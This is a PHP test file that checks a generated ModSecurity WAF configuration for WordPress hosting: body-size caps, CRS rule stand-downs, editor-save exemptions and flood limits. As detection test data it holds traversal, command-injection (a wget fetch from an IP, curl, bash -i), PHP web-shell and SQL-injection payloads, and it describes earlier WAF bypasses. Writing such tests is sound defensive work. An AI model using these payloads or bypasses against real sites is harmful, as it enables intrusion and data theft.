<?php
/*
 * SERV-148: how much of a request the Apache WAF inspects.
 *
 * ModSecurity 2 on cPanel (EA4) and on EL8 has no PCRE JIT, and several CRS
 * 4.7 rules cost roughly the square of a field's length. Our config inspected
 * form bodies up to 10 MB with no explicit regex limit. On AlmaLinux 8,
 * mod_security 2.9.6, our ruleset, anonymous requests: a 455 KB form body
 * took 15-26 s, a 455 KB single value more than 60 s, and a 455 KB text
 * field in an upload more than 70 s -- each holding an Apache worker and a
 * CPU, for anyone who sends one.
 *
 * With the bounds below, on the same box, every crafted body (455 KB and
 * 2.1 MB, four shapes) took 0.65 s or less; the whole body still reached
 * PHP; a 5 MB upload, a logged-in and a logged-out 850 KB Elementor save,
 * a WooCommerce checkout and a Gutenberg JSON save all returned 200; and
 * rules 30110-30113 and the CRS SQL-injection rules still refused.
 *
 * ModSecurity cannot run here, so this asserts the generated config; the
 * behaviour was measured on the test server (SERV-148 hand-off).
 */
require_once __DIR__ . '/assert.php';
$ctx     = require __DIR__ . '/bootstrap.php';
$sandbox = $ctx['sandbox'];

$cdir = $sandbox . '/wafconf-bounds';
$idir = $sandbox . '/wafinc-bounds';
@mkdir($cdir, 0700, true);
@mkdir($idir, 0700, true);
WAFInstaller::setConfDir($cdir);
WAFInstaller::setIncludeDir($idir);
WAFInstaller::setRunner(fn(string $cmd) => ['out' => 'Syntax OK', 'code' => 0]);

$read = function () use ($cdir): string {
    return str_replace("\r\n", "\n", (string) @file_get_contents($cdir . '/serverscrub-waf.conf'));
};

t_ok(!empty(WAFInstaller::setMode('on')['success']), 'the config is written against the sandbox');
$conf = $read();

// ── Form / JSON bodies: inspected to the cap, delivered whole ──────────────
t_ok((bool) preg_match('/^\s*SecRequestBodyLimitAction\s+ProcessPartial\s*$/m', $conf),
     'ProcessPartial: a body past the cap is inspected up to it and still delivered, so no '
   . 'Elementor or Gutenberg save is refused for its size (Reject was the 4.37.0 413)');
// Shakaal 4.42.1 #74: at 16 KB ProcessPartial cut the body, so a payload
// behind 20 KB of padding passed every rule, ServerScrub's own included -- a
// regression against 4.42.0. The assertion that pinned 16384 here was
// reversed with that finding, not to make this pass.
t_ok((bool) preg_match('/id:30101,phase:1,pass,nolog,ctl:requestBodyLimit=10485760"/', $conf),
     'form and JSON bodies are read to 10 MB: cut at 16 KB, anything behind 20 KB of padding passed every rule');
t_ok((bool) preg_match('/SecRule REQUEST_HEADERS:Content-Type "@rx \(\?i\)\^multipart\/form-data" \\\\\n\s+"id:30102,phase:1,pass,nolog,ctl:requestBodyLimit=134217728"/', $conf),
     'uploads keep 128 MB: a multipart body cut at the cap is a parse error, and the 5 MB '
   . 'upload failed with 500 when it was cut');
t_ok(strpos($conf, 'id:30101') < strpos($conf, 'id:30102'),
     'the multipart rule comes after the general cap, so it is the one that wins for uploads');

// ── Multipart text: 10 MB as before, refused in Blocking only ───────────────
// Shakaal 4.42.1 #71: at 32 KB, forced in every mode, a classic-editor save
// with a multipart field plugin and a 40 KB post got 400 (On) and 413
// (Watching). The assertions that pinned 32 KB and "every mode" were reversed
// with that finding, not to make this pass. #84 moved the deny mark to the
// last link of each chain; the patterns below allow it there.
t_ok((bool) preg_match('/^\s*SecRequestBodyNoFilesLimit\s+10485760\s*$/m', $conf),
     'an upload carries up to 10 MB of form text, as in 4.42.0: a 40 KB classic-editor post in a multipart form is a save, not an attack');
t_ok((bool) preg_match('/SecRule REQBODY_PROCESSOR "@streq MULTIPART" \\\\\n\s+"id:30103,phase:2,deny,status:413,[^"]*chain,/', $conf)
     && (bool) preg_match('/^\s+SecRule REQBODY_ERROR "!@eq 0" "setenv:SG_WAF_DENIED=1"$/m', $conf),
     'in Blocking mode an upload past that, or one that cannot be parsed, is refused with 413 (#84: marked on the last link)');
$p30103 = strpos($conf, 'id:30103');
t_ok($p30103 > strpos($conf, 'id:30113'),
     '30103 comes after ServerScrub\'s own four refusals, so a PEAR attack in an upload is still named as one');

// ── Past 16 KB of form data: the CRS attack rules stand down (#73, #74, #76) ─
// Shakaal 4.42.1 #73: one unauthenticated 455 KB multipart field held Apache
// for 106 s, 2 MB for minutes: CRS 941140/941170 and others cost the square
// of a field's length. #74: the stand-down covers form and JSON bodies, which
// are read whole. #76: it was done with ctl:ruleRemoveTargetByTag, which
// ModSecurity checks for every rule and every field -- 9990 fields with 1 KB
// names cost 12 s of CPU, 9000 x 1.1 KB values 4.9 s. The rule ranges are
// removed instead (one check per rule): 10 MB of that shape, under 0.5 s.
// The target-removal form pinned here in #73/#74 was reversed with #76.
$stand = 'setvar:tx\.sg_own=1,ctl:auditLogParts=-I,ctl:ruleRemoveById=930000-944999"';
t_ok((bool) preg_match('/SecRule REQBODY_PROCESSOR "@streq MULTIPART" \\\\\n\s+"id:30107,phase:2,pass,nolog,t:none,chain"\n\s+SecRule ARGS_COMBINED_SIZE "@gt 16384" "' . $stand . '/', $conf),
     'an upload with more than 16 KB of form text sets aside the CRS attack rules (930-944), which cost the square of a field');
t_ok((bool) preg_match('/SecRule REQBODY_PROCESSOR "!@streq MULTIPART" \\\\\n\s+"id:30104,phase:2,pass,nolog,t:none,chain"\n\s+SecRule REQUEST_BODY_LENGTH "@gt 16384" "' . $stand . '/', $conf),
     'and so does a form or JSON body past 16 KB, which is read whole');
t_ok(strpos($conf, 'ruleRemoveTargetByTag=OWASP_CRS;ARGS,') === false && strpos($conf, 'ruleRemoveTargetByTag=OWASP_CRS;ARGS_NAMES') === false,
     'NOT by removing targets from every CRS rule: that check runs per rule per field and cost 12 s on 9990 fields');
t_ok(strpos($conf, '"@detectXSS"') !== false && (bool) preg_match('/id:30105,phase:2,deny,status:403,[^"]*chain/', $conf),
     'NOT A BYPASS: every field of such a body is still checked for XSS, by libinjection (linear, the engine of CRS 941100)');
t_ok(strpos($conf, '"@detectSQLi"') !== false && (bool) preg_match('/id:30106,phase:2,deny,status:403,[^"]*chain/', $conf),
     'and for SQL injection (CRS 942100\'s engine)');
$big = substr($conf, (int) strpos($conf, 'id:30104'));
$big = substr($big, 0, (int) strpos($big, "\n\n"));
t_ok($big !== '' && strpos($big, 'ruleEngine') === false, 'the large-body rules follow the mode: Watching logs, never refuses');
$inc = strpos($conf, 'IncludeOptional');
t_ok($inc === false || strpos($conf, 'id:30106') < $inc, 'they come before the CRS is included, or the CRS has already spent the minute');
t_ok(strpos($conf, 'id:30110') < strpos($conf, 'id:30104'), 'and after our own refusals, which still read every field');

// ── What the CRS caught past 16 KB, ours now catches (#74) ─────────────────
// Behind padding the CRS-only LFI, RCE and PHP rules stood down and those
// payloads passed. 30108 (traversal, system files, shell; one rule, so one
// decode per field -- #76) and 30114 (PHP tag) read every field and name of
// a large body. Run here on the payloads Shakaal used, and on text real
// saves carry, as ModSecurity would after its transforms.
$own = [];
foreach (['30108', '30114'] as $id) {
    t_ok((bool) preg_match('/SecRule TX:SG_OWN "@eq 1" \\\\\n\s+"id:' . $id . ',phase:2,deny,status:403,[^"]*chain[^"]*"\n(?:\s+SecRule &TX:SG_EDITOR "@eq 0" "chain"\n)?\s+SecRule ARGS\|ARGS_NAMES "@rx ((?:[^"\\\\]|\\\\.)*)" "t:none,t:utf8toUnicode,t:urlDecodeUni,t:removeNulls(?:,setenv:SG_WAF_DENIED=1)?"/', $conf, $mm),
         "rule $id reads every field and field name of a large body, decoded, and refuses");
    $own[$id] = '/' . str_replace('/', '\/', $mm[1] ?? 'NEVER') . '/';
}
$caught = function (string $v) use ($own): array {
    $v = str_replace("\0", '', urldecode($v));
    return array_keys(array_filter($own, function ($rx) use ($v) { return (bool) @preg_match($rx, $v); }));
};
foreach ([
    ['../../../../etc/passwd', '30108'], ['....//....//etc/shadow', '30108'], ['/proc/self/environ', '30108'],
    [';cat /etc/passwd', '30108'], ['x|wget http://198.51.100.7/s.sh', '30108'], ['$(curl -s http://x/y)', '30108'],
    ["a\nbash -i", '30108'], ['&& id;', '30108'], ['..\\..\\Windows\\win.ini', '30108'], ['/ETC/PASSWD', '30108'],
    ['<?php system($_GET[1]); ?>', '30114'], ['<?=`id`?>', '30114'], ['%3C%3Fphp%20eval(1)', '30114'], ['<?PHP eval(1);', '30114'],
] as $c) {
    t_ok(in_array((int) $c[1], $caught($c[0]), true), "a large body carrying '{$c[0]}' is refused by {$c[1]}, as the OWASP rule would have done below 16 KB");
}
foreach ([
    'Read the <a href="../about/">about page</a> and the ../images folder',
    'We cat-sit; bash the drums & curl up. The id is 42; sh!',
    '<div class="elementor-widget-container"><p>Q&amp;A: what is <?xml?></p></div>',
    '{"settings":{"_css_classes":"rm-hero","id":"5f2c1a"}}',
    'Etc/passwords are never emailed. See /var/www/proc/self-help.',
] as $ok) {
    t_eq([], $caught($ok), 'ordinary page text in a large save is not refused: ' . substr($ok, 0, 40));
}
t_ok(strpos($conf, 'id:30109') === false, '30109 was folded into 30108 (#76): three decodes per field were a third of the CPU');

// ── Bodies no rule can read in bounded time (#74, #76, #78, #80) ───────────
// 10 MB of "a=&a=&..." is 3.5 million fields and held Apache for minutes;
// "&" alone cost 4.9 s to count. #76: 9990 fields of 1 KB names stayed under
// every bound and cost 12 s. #80: a 900-item menu is 10,817 fields, which a
// 10000 limit refused. Measured with this config: every shape under 2 s.
t_ok((bool) preg_match('/"id:30116,phase:2,deny,status:413,[^"]*skipAfter:SERVERSCRUB_PHASE2_END/', $conf)
     && strpos($conf, 'SecRule &ARGS "@gt 25000"') !== false,
     'more than 25000 fields is refused -- a 900-item WordPress menu (10,817) is not');
t_ok((bool) preg_match('/SecRule &ARGS "@gt 1000" \\\\\n\s+"id:30143,phase:2,deny,status:413,[^"]*skipAfter:SERVERSCRUB_PHASE2_END,chain,[^"]*"\n\s+SecRule ARGS_COMBINED_SIZE "@gt 1048576"/', $conf),
     'over 1000 fields AND over 1 MB of data is refused: that is the 12 s shape, and no menu or bulk list carries 1 MB');
t_ok((bool) preg_match('/SecRule ARGS_NAMES "@gt 1024" \\\\\n\s+"id:30142,phase:2,pass,nolog,t:none,t:length,setvar:tx\.sg_longname=1"/', $conf)
     && (bool) preg_match('/SecRule TX:SG_LONGNAME "@eq 1" \\\\\n\s+"id:30117,phase:2,deny,status:413,[^"]*skipAfter:SERVERSCRUB_PHASE2_END/', $conf),
     'a field name over 1 KB is found by 30142 and refused by 30117 on a flag, so the log line keeps its id (#78: the name itself cut it off)');
t_ok((bool) preg_match('/"id:30140,phase:2,deny,status:413,[^"]*chain[^"]*"\n\s+SecRule REQUEST_BODY "@rx \(\?:\[\^&\]\{0,2\}\+&\)\{64\}" "t:none(?:,setenv:SG_WAF_DENIED=1)?"/', $conf),
     'and a run of empty or one-letter fields ("&&&", "a&a&") is answered from the raw body before anything counts them');
$p30104 = strpos($conf, 'id:30104');
foreach (['30140', '30116', '30143', '30142', '30117'] as $id) {
    t_ok(strpos($conf, "id:$id,") !== false && strpos($conf, "id:$id,") < strpos($conf, 'id:30110') && strpos($conf, "id:$id,") < $p30104,
         "flood rule $id is among the first phase-2 rules, so nothing walks the fields before it");
}
t_ok((bool) preg_match('/^\s*SecMarker SERVERSCRUB_PHASE2_END\s*$/m', $conf)
     && strpos($conf, 'SecMarker SERVERSCRUB_PHASE2_END') > strpos($conf, 'id:30114'),
     'the skip lands after ServerScrub\'s own body rules');
$flood = substr($conf, (int) strpos($conf, 'id:30140'));
$flood = substr($flood, 0, (int) strpos($flood, 'id:30110'));
$flood = preg_replace('/^\s*#.*$/m', '', $flood);   // the comments name ruleEngine; the rules must not
t_ok($flood !== '' && strpos($flood, 'ruleEngine') === false, 'they follow the mode: Watching logs them, never refuses');

// ── A cookie name is not a login (#75) ─────────────────────────────────────
t_ok(strpos($conf, 'requestBodyAccess=Off') === false && strpos($conf, 'id:30100') === false,
     'no rule switches body inspection off: a forged wordpress_logged_in_ cookie did, for any 64 KB editor-path body');

// ── JSON: parsed to 2 MB; past that it cannot be checked (#74, #77) ────────
t_ok((bool) preg_match('/"id:30141,phase:1,pass,nolog,t:none,chain"\n\s+SecRule REQUEST_HEADERS:Content-Length "@le 2097152" "ctl:requestBodyProcessor=JSON"/', $conf),
     'every JSON body up to 2 MB is parsed into fields: a 62-byte JSON SQL injection passed when only large ones were');
t_ok((bool) preg_match('/"id:30144,phase:2,deny,status:413,[^"]*chain,[^"]*"\n\s+SecRule REQUEST_BODY_LENGTH "@gt 2097152"/', $conf),
     'JSON past 2 MB, which nothing can check (the parser is superlinear, libinjection reads only the start), is refused in Blocking');
$j = substr($conf, (int) strpos($conf, 'id:30144')); $j = substr($j, 0, (int) strpos($j, "\n\n"));
t_ok($j !== '' && strpos($j, 'ruleEngine') === false && strpos($j, 'skipAfter') === false,
     'and logged in Watching, where the raw checks still run after it');
foreach (['30118', '30119'] as $id) {
    t_ok((bool) preg_match('/"id:' . $id . ',phase:2,deny,status:403,[^"]*chain[^"]*"\n\s+SecRule REQBODY_PROCESSOR "!@rx \^\(\?:URLENCODED\|MULTIPART\|JSON\)\$" "chain"\n\s+SecRule REQUEST_BODY /', $conf),
         "rule $id reads a large raw body only when nothing parsed it into fields");
}

// ── Editor saves: one field excused from the OWASP XSS checks (#79, #81) ───
// #79: a 4-widget Elementor save (a heading, a paragraph with a link, an
// image, a button) got 403 from CRS 932370/941160/941400 in 4.42.0 and
// 4.42.1; an HTML widget with a Maps iframe or a gtag script, at every size.
// Gutenberg saves hit 941140/941160 once JSON was parsed (#77).
// #81: the first exemption keyed on "@endsWith /wp-admin/admin-ajax.php" and
// on ?rest_route for any script, and excused the whole OWASP set plus our
// PHP-tag check: /save.php/wp-admin/admin-ajax.php (PATH_INFO runs save.php)
// let "<?php system(...)" in "actions" through, unauthenticated. The #79
// assertions that pinned that form were reversed with #81.
// SERV-184: the assertion that pinned 30145's text (bare path, no query
// string) was replaced by the behavioural checks below, after $asked: a
// genuine Elementor save to admin-ajax.php?lang=en (WPML, Polylang) did not
// qualify, and 30105 refused it. What #81 fixed -- PATH_INFO, "//", %-codes,
// dots -- is asked of the generated regex there, path by path.
// #82 (Shakaal ed46881): those two rules matched /wp-json/wp/v2/posts|pages/N
// with nothing after it, and real Gutenberg (@wordpress/api-fetch) adds
// ?_locale=user to every call, so no real save ever qualified; reusable
// blocks and custom types neither. The #81 assertions that pinned the bare
// path were reversed with #82; these ask the generated regexes themselves.
$rxOf = function (string $id, string $var) use ($conf): string {
    $blk = substr($conf, (int) strpos($conf, "id:$id,")); $blk = substr($blk, 0, (int) strpos($blk, "\n    SecRule"));
    return preg_match('/SecRule ' . preg_quote($var, '/') . ' "@rx ([^"]+)"/', $blk, $m) ? $m[1] : '';
};
$asked = function (string $rx, string $s): bool { return $rx !== '' && (bool) preg_match('#' . str_replace('#', '\#', $rx) . '#', $s); };
$rx45 = $rxOf('30145', 'REQUEST_URI_RAW');
foreach (['/wp-admin/admin-ajax.php', '/blog/wp-admin/admin-ajax.php', '/wp-admin/admin-ajax.php?lang=en', '/wp-admin/admin-ajax.php?wpml_lang=fr&lang=fr'] as $u) {
    t_ok($asked($rx45, $u), "an Elementor save to $u qualifies (SERV-184: a translation plugin's ?lang= cost a refused save)");
}
foreach (['/save.php/wp-admin/admin-ajax.php', '//wp-admin/admin-ajax.php', '/wp-admin/./admin-ajax.php', '/wp-admin/admin-ajax.php/x',
          '/wp-admin/admin%2Dajax.php', '/blog.v2/wp-admin/admin-ajax.php', '/wp-admin/admin-ajax.php/x?lang=en', '/x.php?/wp-admin/admin-ajax.php'] as $u) {
    t_ok(!$asked($rx45, $u), "but $u does not: no PATH_INFO, \"//\", %-codes or dots in folders, with or without a query (#81)");
}
$b45 = substr($conf, (int) strpos($conf, 'id:30145,')); $b45 = substr($b45, 0, (int) strpos($b45, "\n    SecRule"));
t_ok(strpos($b45, 'SecRule &ARGS_GET:actions "@eq 0" "chain"') !== false,
     'a page field in the query string voids the exemption: only the form body\'s page is excused');
t_ok(strpos($b45, 'SecRule &ARGS:action "@eq 1" "chain"') !== false && strpos($b45, 'SecRule ARGS_POST:action "@streq elementor_ajax" "chain"') !== false
     && strpos($b45, 'SecRule &ARGS "@lt 50"') !== false,
     'and still one form action, elementor_ajax, few fields (#81)');
t_ok(strpos($b45, 'ctl:ruleRemoveTargetByTag=attack-xss;ARGS:actions,ctl:ruleRemoveTargetById=932370;ARGS:actions,ctl:ruleRemoveTargetById=934100;ARGS:actions,ctl:ruleRemoveTargetById=932130;ARGS:actions,ctl:ruleRemoveTargetById=942190;ARGS:actions') !== false,
     'and excuses, on the page field only, the OWASP XSS set, the two editor rules and the two that refused Elementor forms and phone numbers (SERV-184)');
t_ok(strpos($conf, 'ruleRemoveTargetById=932130;ARGS:content') === false && strpos($conf, 'ruleRemoveTargetById=942190;ARGS:content') === false,
     'those two stay on for Gutenberg\'s page field, where they were never measured refusing a save');
$pretty = $rxOf('30148', 'REQUEST_URI_RAW');
$plain  = $rxOf('30149', 'REQUEST_URI_RAW');
$route  = $rxOf('30149', 'ARGS_GET:rest_route');
foreach (['/wp-json/wp/v2/pages/42?_locale=user', '/wp-json/wp/v2/posts/7', '/wp-json/wp/v2/posts/7/autosaves?_locale=user',
          '/wp-json/wp/v2/blocks/9?_locale=user', '/wp-json/wp/v2/product/9?_locale=user', '/blog/wp-json/wp/v2/posts/7?_locale=user'] as $u) {
    t_ok($asked($pretty, $u), "a real Gutenberg save to $u qualifies -- without it every real save is refused (#82)");
}
foreach (['/wp-json/wp/v2/pages/42?_locale=user&x=1', '/wp-json/wp/v2/pages/42?x=1', '/wp-json/wp/v2/users/1?_locale=user',
          '/wp-json/wp/v2/comments/1', '/wp-json/wp/v2/media/3', '/wp-json/wp/v2/posts', '/save.php/wp-json/wp/v2/posts/1',
          '/wp-json//wp/v2/posts/1', '/wp-json/wp/v2/posts/1/../../../../save.php', '/wp-json/wp/v2/posts/1?rest_route=/wp/v2/posts/1'] as $u) {
    t_ok(!$asked($pretty, $u), "$u does not qualify: another query, a non-post route, or a path trick (#81)");
}
foreach (['/index.php?rest_route=/wp/v2/pages/42&_locale=user', '/?rest_route=/wp/v2/pages/42', '/blog/?rest_route=/wp/v2/posts/7/autosaves&_locale=user'] as $u) {
    t_ok($asked($plain, $u), "plain permalinks: $u qualifies");
}
foreach (['/index.php?rest_route=/wp/v2/pages/42&_locale=user&b=2', '/index.php?b=2&rest_route=/wp/v2/pages/42', '/x.php?rest_route=/wp/v2/pages/42'] as $u) {
    t_ok(!$asked($plain, $u), "plain permalinks: $u does not -- the query is rest_route and _locale only, on / or index.php");
}
t_ok($asked($route, '/wp/v2/blocks/9') && $asked($route, '/wp/v2/product/9') && !$asked($route, '/wp/v2/users/1') && !$asked($route, '/wp/v2/pages'),
     'rest_route names a post of any type, never a user, a comment or a list');
// #84: in phase 1, so it precedes the OWASP phase-2 rules even where they are
// loaded before this file; JSON by Content-Type, as 30141 decides; the XSS
// family by id range (cheaper per field than by tag). Reverses the #82 form
// (phase 2, REQBODY_PROCESSOR, &ARGS < 200), which came too late there.
foreach (['30148', '30149'] as $id) {
    $blk = substr($conf, (int) strpos($conf, "id:$id,")); $blk = substr($blk, 0, (int) strpos($blk, "\n    SecRule"));
    t_ok(strpos($blk, "id:$id,phase:1,pass,nolog,t:none,chain") !== false
         && strpos($blk, 'SecRule REQUEST_HEADERS:Content-Type "@rx (?i)^application/json" "chain"') !== false
         && strpos($blk, 'SecRule REQUEST_HEADERS:Content-Length "@le 2097152" "setvar:tx.sg_own=1,setvar:tx.sg_editor=1,ctl:ruleRemoveTargetById=941000-941999;ARGS:content,') !== false,
         "$id: a block-editor save is POST of JSON up to 2 MB, excused in phase 1 -- in phase 2 it came after OWASP rules loaded first, and every save with a link was refused (#84)");
}
t_ok(strpos($conf, "SecRule REQUEST_METHOD \"@streq POST\" \\\n        \"id:30148,") !== false, 'and it is POST');
// 920450: api-fetch sends an update as POST + X-HTTP-Method-Override: PUT,
// which OWASP 920450 refuses. Only that header name, only on those requests.
foreach (['30152' => 'REQUEST_URI_RAW', '30153' => 'ARGS_GET:rest_route'] as $id => $v) {
    $blk = substr($conf, (int) strpos($conf, "id:$id,")); $blk = substr($blk, 0, (int) strpos($blk, "\n    SecRule"));
    t_ok(strpos($blk, 'phase:1,') !== false && strpos($blk, 'SecRule REQUEST_HEADERS:X-HTTP-Method-Override "@rx ^(?:PUT|PATCH)$"') !== false
         && substr_count($blk, 'ctl:') === 1 && strpos($blk, 'ctl:ruleRemoveTargetById=920450;REQUEST_HEADERS_NAMES:X-HTTP-Method-Override"') !== false,
         "$id lets that one header name past 920450 in phase 1, only with PUT/PATCH, and nothing else");
}
t_eq($pretty, $rxOf('30152', 'REQUEST_URI_RAW'), 'the header is excused on exactly the URLs the content exemption accepts');
t_eq($plain, $rxOf('30153', 'REQUEST_URI_RAW'), 'and on the plain-permalink form the same way');
// libinjection read a quoted link in ordinary block HTML as SQL (<a href="/x/">);
// in the page field it must also find SQL words.
$sqlw = $rxOf('30151', 'MATCHED_VAR');
t_ok((bool) preg_match('/SecRule TX:SG_EDITOR "@eq 1" \\\\\n\s+"id:30151,phase:2,deny,[^"]*chain[^"]*"\n\s+SecRule ARGS:content "@detectSQLi" "[^"]*chain"\n\s+SecRule MATCHED_VAR "@rx /', $conf),
     'the page field still goes through libinjection SQLi (30151), with SQL words as a second condition');
t_ok((bool) preg_match('/SecRule TX:SG_EDITOR "@eq 1" \\\\\n\s+"id:30150,[^"]*"\n\s+SecRule ARGS\|!ARGS:content\|ARGS_NAMES "@detectSQLi"/', $conf)
     && (bool) preg_match('/"id:30106,[^"]*"\n\s+SecRule &TX:SG_EDITOR "@eq 0" "chain"\n\s+SecRule ARGS\|ARGS_NAMES "@detectSQLi"/', $conf),
     'every other field of an editor save gets plain libinjection SQLi (30150); 30106 stands aside only then');
foreach (["x' union select user_pass from wp_users-- -", "1' or '1'='1", "x' or 1-- -", "1' and sleep(5)-- -", "1'; drop table wp_users; -- ",
          '1 and (select 1 from wp_users)', "1' and extractvalue(1,concat(0x7e,version()))-- -", "'; insert into wp_users (user_login) values ('x')-- "] as $a) {
    t_ok($asked($sqlw, $a), "SQL injection \"$a\" in the page field still has the SQL words 30151 needs");
}
foreach (['<p>Hello <a href="/x/">world</a></p>', '<p>Answer "yes" or "no" on <a href="/form/">the form</a></p>',
          '<p>Delete from your cart, then insert into the form. Select a size from the list.</p>', '<p>Alter table settings in the panel</p>'] as $g) {
    t_ok(!$asked($sqlw, $g), "ordinary page text \"$g\" has none of them");
}
foreach (['30145', '30148', '30149'] as $id) {
    $blk = substr($conf, (int) strpos($conf, "id:$id,")); $blk = substr($blk, 0, (int) strpos($blk, "\n    SecRule"));
    t_ok($blk !== '' && strpos($blk, 'OWASP_CRS;') === false && strpos($blk, 'REQUEST_COOKIES') === false && strpos($blk, '@endsWith') === false,
         "$id excuses no whole OWASP set, reads no cookie (#75) and matches no path suffix (#81)");
    t_ok(strpos($blk, 'ruleRemoveTargetById=30114') === false && strpos($blk, 'ruleRemoveTargetById=30108') === false && strpos($blk, 'ruleRemoveTargetById=30106') === false,
         "$id leaves our PHP-tag, traversal/shell and SQL-injection checks on the page field");
}
t_eq(['932370', '934100'], WAFInstaller::EDITOR_FP_RULES, 'the non-XSS OWASP rules excused on the page field are the two measured on genuine editor HTML, no more');
t_eq(['942100', '942240'], WAFInstaller::GUTENBERG_FP_RULES, 'and on Gutenberg\'s page field alone, OWASP libinjection SQLi, which read a link as SQL (#82), and 942240, which could not finish on a page of 60 paragraphs and logged an error on every save (Docker, 4.42.3)');
t_ok(strpos($conf, 'ctl:ruleRemoveTargetById=942100;ARGS:actions') === false, 'Elementor\'s field keeps OWASP libinjection SQLi');
t_ok(!preg_match('/ruleRemoveTargetBy(?:Tag|Id)=[^,"]*;ARGS(?:_NAMES)?[,"]/', $conf),
     'no exclusion removes a whole collection, only the one field');
t_ok((bool) preg_match('/SecRule TX:SG_EDITOR "@eq 1" \\\\\n\s+"id:30146,[^"]*"\n\s+SecRule ARGS\|!ARGS:actions\|!ARGS:content\|ARGS_NAMES/', $conf),
     'for an editor save, libinjection XSS (30146) reads every field but the page field');
t_ok((bool) preg_match('/"id:30105,[^"]*"\n\s+SecRule &TX:SG_EDITOR "@eq 0" "chain"/', $conf),
     'and 30105, which reads every field, stands aside only then');
t_ok(strpos($conf, 'id:30147') === false && !preg_match('/"id:30114,[^"]*"\n\s+SecRule &TX:SG_EDITOR/', $conf),
     'the PHP-tag check (30114) never stands aside: PHP in "actions" passed through the #79 form');
t_ok(strpos($conf, 'id:30145') < $p30104 && strpos($conf, 'id:30148') < $p30104 && strpos($conf, 'id:30149') < $p30104, 'the editor rules come before the stand-ins they switch');
$wc = t_fn_body((string) file_get_contents(__DIR__ . '/../backend/lib/WAFInstaller.php'), 'writeConfig', 'php');
t_ok($wc !== '' && strpos($wc, 'id:30152') !== false && strpos($wc, 'id:30153') < strpos($wc, '{$rules}'), 'the 920450 exemption is written before the OWASP rules it switches');
Database::setSetting('waf_body_cap', '65536');
WAFInstaller::setMode('on');
t_contains($read(), '"@gt 65536"', 'an operator who raises the body cap raises this threshold with it');
Database::setSetting('waf_body_cap', '16384');
WAFInstaller::setMode('on');

// ── #85: a form body over 2 MB is refused before ModSecurity splits it ────
// 10 MB of bare "&" (ten million empty fields) cost 9.6 s of httpd CPU in the
// gate, all of it in ModSecurity's own split, before any phase-2 rule. Only
// a phase-1 refusal, on Content-Length, comes before that.
$blk = substr($conf, (int) strpos($conf, 'id:30155,')); $blk = substr($blk, 0, (int) strpos($blk, "\n    SecRule"));
t_ok(strpos($blk, 'id:30155,phase:1,deny,status:413,') !== false && strpos($blk, 'SecRule REQUEST_HEADERS:Content-Length "@gt 2097152" "chain"') !== false
     && strpos($blk, '"t:none,setenv:SG_WAF_DENIED=1"') !== false,
     'a form body over 2 MB is refused in phase 1, before the split that cost 9.6 s');
t_ok(strpos($conf, 'id:30155,') < (int) strpos($conf, 'id:30140,'), 'it comes before every phase-2 rule of ours');
$ed = preg_match('/SecRule REQUEST_URI_RAW "!@rx ([^"]+)"/', $blk, $mm) ? $mm[1] : '';
foreach (['/wp-admin/admin-ajax.php', '/blog/wp-admin/post.php', '/wp-admin/nav-menus.php?action=edit&menu=3'] as $u) {
    t_ok($ed !== '' && preg_match('~' . $ed . '~', $u) === 1, "an editor save to $u keeps the 10 MB cap: Elementor pages can be larger than 2 MB");
}
foreach (['/save.php', '/contact/', '/x.php/wp-admin/admin-ajax.php', '/wp-admin/admin-ajax.php/x', '/wp-admin/options.php', '//wp-admin/admin-ajax.php'] as $u) {
    t_ok($ed !== '' && preg_match('~' . $ed . '~', $u) !== 1, "$u is not an editor screen: over 2 MB it is refused");
}
WAFInstaller::setMode('detectiononly');
$d85 = $read();
$blk = substr($d85, (int) strpos($d85, 'id:30155,')); $blk = substr($blk, 0, (int) strpos($blk, "\n    SecRule"));
t_ok($blk !== '' && strpos($blk, 'SG_WAF_DENIED') === false && strpos($blk, 'ctl:ruleEngine') === false, 'in Watching 30155 marks nothing and forces no blocking');
t_ok(strpos($blk, '"t:none,ctl:requestBodyAccess=Off"') !== false && substr_count($d85, 'requestBodyAccess=Off') === 1,
     'in Watching that body is not read, so not split either -- and 30155 is the only rule anywhere that does this');
WAFInstaller::setMode('on');

// ── Regex limits ───────────────────────────────────────────────────────────
t_ok((bool) preg_match('/^\s*SecPcreMatchLimit\s+1500\s*$/m', $conf)
     && (bool) preg_match('/^\s*SecPcreMatchLimitRecursion\s+1500\s*$/m', $conf),
     'the regex limits are set explicitly (1500, ModSecurity\'s own default), not left to the build');

// ── Watching mode logs it, never refuses it (Shakaal 4.42.1 #71) ────────────
WAFInstaller::setMode('detectiononly');
$dconf = $read();
// #84 reversed this line's "setenv:SG_WAF_DENIED=1" on the chain starter: set
// there it marked every multipart post, and in Watching too (see
// test_waf_deny_marker_last_link.php).
t_ok((bool) preg_match('/"id:30103,phase:2,deny,status:413,log,auditlog,[^"]*chain,/', $dconf)
     && (bool) preg_match('/^\s+SecRule REQBODY_ERROR "!@eq 0"$/m', $dconf),
     'in DetectionOnly 30103 is still there, so an unreadable upload is logged');
$r30103 = substr($dconf, (int) strpos($dconf, 'id:30103'));
$r30103 = substr($r30103, 0, (int) (strpos($r30103, "\n\n") ?: strlen($r30103)));
t_ok($r30103 !== '' && strpos($r30103, 'ctl:ruleEngine=On') === false,
     'WATCHING MEANS WATCHING: nothing in 30103 switches blocking on, so a long multipart save is never refused there');
t_ok(strpos($dconf, 'REQBODY_ERROR_MSG') === false,
     'and it is not matched on the error message, which ModSecurity leaves empty in DetectionOnly (30103 never fired there)');
t_ok(strpos($dconf, 'ctl:ruleEngine=Off') === false, 'and nothing switches the engine off for it');
t_ok(!preg_match('/"id:30103,[^"]*ctl:ruleEngine/', $dconf),
     'ctl is on the last link, not the chain starter, or every upload would switch blocking on');

// ── The panel says how much is checked ─────────────────────────────────────
$st = WAFInstaller::status();
$txt = (string) ($st['inspection']['text'] ?? '');
// #85 reversed "form bodies up to 10240 KB": outside the editors the cap is 2 MB now.
t_contains($txt, 'form bodies up to 2048 KB, and up to 10240 KB in a save from the WordPress editors', 'the panel says how much of a form body is checked, and where the larger cap applies (#85)');
t_contains($txt, 'empty fields sent to one of those editor screens', 'and does not hide that the split cost remains on those screens (#85)');
t_contains($txt, 'more than 25000 fields', 'and that a flood of fields is refused, so an operator seeing 413s knows why (10000 before #80)');
t_contains($txt, 'JSON bodies up to 2048 KB', 'JSON is said to be checked to 2 MB, not 10 (#77: past 2 MB nothing reads it)');
t_contains($txt, 'not replaced', 'the OWASP classes with no stand-in are named, not implied to be covered');
t_contains($txt, 'not checked for XSS', 'and the editor-save exception is stated (#79)');
t_contains($txt, 'still checked for PHP code', 'and what still applies to it (#81: PHP passed through the first form)');
